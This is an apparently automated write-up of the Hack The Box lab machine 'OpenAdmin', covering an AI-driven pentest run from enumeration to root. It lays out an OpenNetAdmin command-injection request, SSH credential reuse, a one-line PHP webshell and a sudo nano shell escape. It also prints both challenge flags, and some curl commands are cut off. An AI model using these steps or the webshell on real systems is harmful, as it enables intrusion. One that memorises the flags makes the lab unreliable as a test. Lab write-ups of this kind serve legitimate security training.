# OpenAdmin (HTB machine 222)

- **Difficulty** 43 (Easy), Linux
- **Started** 2026-11-27T09:57:42Z, IP `10.129.138.96`
- **ArTeX task** 120
- **User flag** `b62220783d97fac6490bcd75a170c603` — accepted
- **Root flag** `7dc3a220ffd614aa3199bc7f84dead2c` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 121 blobs referencing `10.129.138.96`.
- ArTeX task `120`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — OpenNetAdmin 18.1.1 unauthenticated OS command injection at /ona/ (exploit-db 47691 pattern) (finding #237, `command injection / unauthenticated RCE`)
  - **high** — Jimmy SSH password equals OpenNetAdmin DB password disclosed by the RCE (finding #238, `credential reuse / exposed credentials`)
  - **high** — Internal Apache vhost docroot writable by jimmy is executed as joanna (mpm_itk), crossing the user boundary (finding #239, `cross-user code execution (writable web root / privilege boundary)`)
  - **high** — joanna can run /bin/nano /opt/priv as root (NOPASSWD) and escape to a root shell (GTFOBins) (finding #240, `sudo misconfiguration / privilege escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.96 (HTB "OpenAdmin", Linux), TCP/80. (finding #237)
- Application: OpenNetAdmin 18.1.1, base path /ona/ (symlink /var/www/html/ona -> /opt/ona/www). (finding #237)
- Vulnerable handler: the ping tool's xajax POST entry point; sink parameter xajaxargs[] element 2 (ip=>...), plus the fixed xajax=window_submit, xajaxargs[]=tooltips, xajaxargs[]=ping fields. (finding #237)
- Same root cause (unescaped shell interpolation of the ip value) is the documented exploit-db 47691 behaviour; no other /ona/ sub-path was tested for a second instance. (finding #237)
- Execution context: www-data, whose readable tree includes /opt/ona/www/** (config with DB credentials) and, via later pivots, the internal group directory. (finding #237)
- Asset: 10.129.138.96 (HTB "OpenAdmin"), sshd on TCP/22. (finding #238)
- Account: jimmy (uid 1000, groups jimmy, internal). (finding #238)
- Credential source: /opt/ona/www/local/config/database_settings.inc.php (world-readable plaintext, db_passwd =<redacted> '<password omitted>!'). (finding #238)
- Related: /var/www/internal/* (mode 770, jimmy:internal); /home/joanna/.ssh/id_rsa referenced by main.php (readable only after this hop; decryption not verified here). (finding #238)
- Host: openadmin / 10.129.138.96 (Linux, Apache 2.4 with mpm_itk loaded). (finding #239)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #237 (critical, `command injection / unauthenticated RCE`) — OpenNetAdmin 18.1.1 unauthenticated OS command injection at /ona/ (exploit-db 47691 pattern)**
- **Attack path:** OpenNetAdmin 18.1.1 at http://10.129.138.96/ona/ exposes an unauthenticated OS command injection in its ping/xajax handler. A single POST whose xajaxargs[] carries ip=>;<command>; is passed to a shell as www-data, and the command output is returned in-band inside the "Ping Results" <pre> block. The endpoint needs no session, cookie or credentials.
- **Reproduction / commands:** (1) Send the injection request (no cookies, no prior login required): curl -s --noproxy '*' -m 30 'http://10.129.138.96/ona/' \ (2) In the XML xajax reply, locate the Ping Results block; the <pre style="padding: 4px;font-family: monospace;"> element contains the command output (uid=33(www-data) ...). (3) Swap id for any shell command, e.g. read the application config: curl -s --noproxy '*' -m 30 'http://10.129.138.96/ona/' \ (4) Enumerate internal reachability with the same primitive, e.g. xajaxargs[]=ip=>;ss -tnlp; and xajaxargs[]=ip=>;curl -s http://127.0.0.1:52846/;.

**Finding #238 (high, `credential reuse / exposed credentials`) — Jimmy SSH password equals OpenNetAdmin DB password disclosed by the RCE**
- **Attack path:** The cleartext MySQL password stored in OpenNetAdmin's config file on host 10.129.138.96 (/opt/ona/www/local/config/database_settings.inc.php, db_login = ona_sys, db_passwd = <redacted>) is reused as the operating-system password of Unix account jimmy, so the www-data foothold obtained through the OpenNetAdmin RCE escalates to a genuine SSH login of a member of the privileged internal group.
- **Reproduction / commands:** (1) As www-data, read the OpenNetAdmin DB configuration: cat /opt/ona/www/local/config/database_settings.inc.php → observe 'db_passwd' => '<password omitted>!'. (2) Try that string as the OS password for jimmy over SSH (paramiko, port 22), see PoC below. (3) On success, confirm identity and reach: id; hostname → uid=1000(jimmy) ... groups=1000(jimmy),1002(internal). ls -la /var/www/internal → drwxrwx--- 2 jimmy internal. (4) Read the internal web app source (cat /var/www/internal/main.php) and note shell_exec('cat /home/joanna/.ssh/id_rsa').

**Finding #239 (high, `cross-user code execution (writable web root / privilege boundary)`) — Internal Apache vhost docroot writable by jimmy is executed as joanna (mpm_itk), crossing the user boundary**
- **Attack path:** On the OpenAdmin host (10.129.138.96), the internal Apache vhost internal.openadmin.htb (bound to 127.0.0.1:52846) uses DocumentRoot /var/www/internal, and that directory is owned by jimmy:internal with mode 770. The same vhost runs under mpm_itk with AssignUserID joanna joanna. Any file that the jimmy account writes into the docroot is therefore executed with the identity of joanna, crossing the OS user boundary: a one-line PHP webshell uploaded by jimmy returned uid=1001(joanna) and read /home/joanna/user.txt.
- **Reproduction / commands:** (1) Obtain a jimmy shell. In this engagement jimmy's SSH password <password omitted>! was recovered from the OpenNetAdmin DB config (/opt/ona/www/local/config/database_settings.inc.php) via the www-data RCE — see finding #238. (2) Confirm the docroot ownership and vhost configuration as jimmy: ssh jimmy@10.129.138.96 # password: <redacted> ls -la /var/www/internal # drwxrwx--- 2 jimmy internal (3) Write a webshell into the docroot (jimmy is the owner, so this succeeds): printf '%s\n' '<?php system($_GET["c"]); ?>' > /var/www/internal/shell.php ls -la /var/www/internal/shell.php # -rw-rw-r-- 1 jimmy jimmy 29 ... shell.php (4) The vhost listens on loopback only, so fetch it from inside the host. Using the existing www-data RCE (finding #237) as the request originator: curl -s -G "http://127.0.0.1:52846/shell.php" \

**Finding #240 (high, `sudo misconfiguration / privilege escalation`) — joanna can run /bin/nano /opt/priv as root (NOPASSWD) and escape to a root shell (GTFOBins)**
- **Attack path:** The sudoers policy on the host openadmin (10.129.138.96) grants user joanna passwordless execution of /bin/nano /opt/priv as any user ((ALL) NOPASSWD). Because GNU nano exposes "Read File" (^R) and "Execute Command" (^X), that allowed invocation is a full command-execution primitive running as uid 0. Using it, the attacker opened a root shell and read /root/root.txt.
- **Reproduction / commands:** (1) Confirm the sudo policy: sudo -n -l Expected: (ALL) NOPASSWD: <redacted> /opt/priv. (2) Start nano as root via sudo: sudo /bin/nano /opt/priv (3) Inside nano press ^R (Ctrl-R, "Read File"), then press ^X (Ctrl-X, "Execute Command") at the "File to insert" prompt. (4) At the "Command to execute:" prompt type: reset; sh 1>&0 2>&0 and press Enter.

### Privilege escalation

- **Finding #237 (critical) — OpenNetAdmin 18.1.1 unauthenticated OS command injection at /ona/ (exploit-db 47691 pattern):** OpenNetAdmin 18.1.1 at http://10.129.138.96/ona/ exposes an unauthenticated OS command injection in its ping/xajax handler. A single POST whose xajaxargs[] carries ip=>;<command>; is passed to a shell as www-data, and the command output is returned in-band inside the "Ping Results" <pre> block. The endpoint needs no session, cookie or credentials.
- **Finding #238 (high) — Jimmy SSH password equals OpenNetAdmin DB password disclosed by the RCE:** The cleartext MySQL password stored in OpenNetAdmin's config file on host 10.129.138.96 (/opt/ona/www/local/config/database_settings.inc.php, db_login = ona_sys, db_passwd = <redacted>) is reused as the operating-system password of Unix account jimmy, so the www-data foothold obtained through the OpenNetAdmin RCE escalates to a genuine SSH login of a member of the privileged internal group.
- **Finding #239 (high) — Internal Apache vhost docroot writable by jimmy is executed as joanna (mpm_itk), crossing the user boundary:** On the OpenAdmin host (10.129.138.96), the internal Apache vhost internal.openadmin.htb (bound to 127.0.0.1:52846) uses DocumentRoot /var/www/internal, and that directory is owned by jimmy:internal with mode 770. The same vhost runs under mpm_itk with AssignUserID joanna joanna. Any file that the jimmy account writes into the docroot is therefore executed with the identity of joanna, crossing the OS user boundary: a one-line PHP webshell uploaded by jimmy returned …
- **Finding #240 (high) — joanna can run /bin/nano /opt/priv as root (NOPASSWD) and escape to a root shell (GTFOBins):** The sudoers policy on the host openadmin (10.129.138.96) grants user joanna passwordless execution of /bin/nano /opt/priv as any user ((ALL) NOPASSWD). Because GNU nano exposes "Read File" (^R) and "Execute Command" (^X), that allowed invocation is a full command-execution primitive running as uid 0. Using it, the attacker opened a root shell and read /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 222).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=120` has status `done`, completed `2026-11-27T10:04:17.567287+00:00`.
- Findings recorded for this task: 4 (finding IDs #237, #238, #239, #240).
- Measured impact recorded in finding reports: #237: Executed live against the target. 15 distinct RCE invocations were made through the helper (id, config read, /etc/passwd, listening-socket enumeration, MySQL queries, localhost vhost requests, file enumeration), and 15 of 15 returned in-band output — the only non-zero results … | #238: 1 of 3 candidate passwords tried against jimmy returned a shell (Revealed, revealed → AuthenticationException; <password omitted>! → success). The paramiko loop breaks on first success, so exactly 3 credentials were attempted. 1 of 1 reuse hypotheses confirmed: the password …

### Source references

- Queue entry: `notes/queue.json` (id 222, slug `openadmin-222`, state `solved`, retired `true`).
- Task record: `data/tasks/120/` (13 files; task name `HTB OpenAdmin (10.129.138.96)`).
- Local ARTEX task DB findings: #237, #238, #239, #240.
- Captured transcripts: `data/transcripts/conv-238.jsonl`, `data/transcripts/conv-239.jsonl`, `data/transcripts/conv-240.jsonl`, `data/transcripts/conv-241.jsonl`, `data/transcripts/exp120-planner.jsonl`, `data/transcripts/exp120-worker-i1560.jsonl`, `data/transcripts/exp120-worker-i1568.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 121 blobs referencing `10.129.138.96`.
- Historical ARTEX run log: `.work/logs/box-222.log` (main checkout).
